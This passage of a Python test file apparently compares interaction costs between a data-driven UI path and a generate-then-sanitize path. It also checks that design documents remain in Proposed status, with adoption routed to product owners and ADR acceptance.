            source_component_id="run_status_card",
            context={},
            principal="dev",
            principal_permissions=PRINCIPAL,
            canonical_state=_canonical_state(),
        )


async def test_matched_task_completes_on_both_paths_and_costs_are_recorded() -> None:
    """Interaction cost at matched task completion (deterministic proxy).

    Both paths complete the same scripted task. The data path needs 3
    client→server messages (create, one incremental patch, one structured
    governed action); the generate-then-sanitize path needs 5 (generate,
    fetch, regenerate, fetch, one free-text chat message — the shipped
    inline-artifact path has no structured action channel) and delivers full
    markup twice instead of one patch.
    """
    data_task, code_task = await run_interaction_cost_comparison()
    assert data_task.completed and code_task.completed  # matched completion
    assert data_task.client_to_server_messages == 3
    assert code_task.client_to_server_messages == 5
    assert data_task.ui_bytes_delivered < code_task.ui_bytes_delivered


def test_proposed_status_restatement() -> None:
    """AC3: the ADR/SPEC Proposed status is restated from the repo files.

    Both instruments are read from disk at test time and must still be
    ``status: Proposed``; the routing contract (GRADUATE → product owners +
    ADR acceptance, never self-authorized adoption) is pinned from the
    research note's disposition text.
    """
    repo = Path(__file__).resolve().parents[4]
    for rel in PROPOSED_INSTRUMENTS:
        text = (repo / rel).read_text(encoding="utf-8")
        front_matter = text.split("---", 2)[1]
        assert re.search(r"^status:\s*Proposed\s*$", front_matter, re.MULTILINE), (
            f"{rel} is no longer Proposed — this leaf's AC3 restatement and "
            "the comparison's framing must be re-read against the new status"
        )
    note = (
        repo / "docs/research/909-human-agent-interaction-generative-ui-mixed-initiative.md"
    ).read_text(encoding="utf-8")
    assert "GRADUATE" in note and "ADR acceptance" in note
    assert "m8j-generative-ui-a2ui-prototype-comparison" in note
    assert ADVISORY_ONLY is True
    assert GRADUATE_ROUTES_TO == ("product owners", "ADR acceptance")
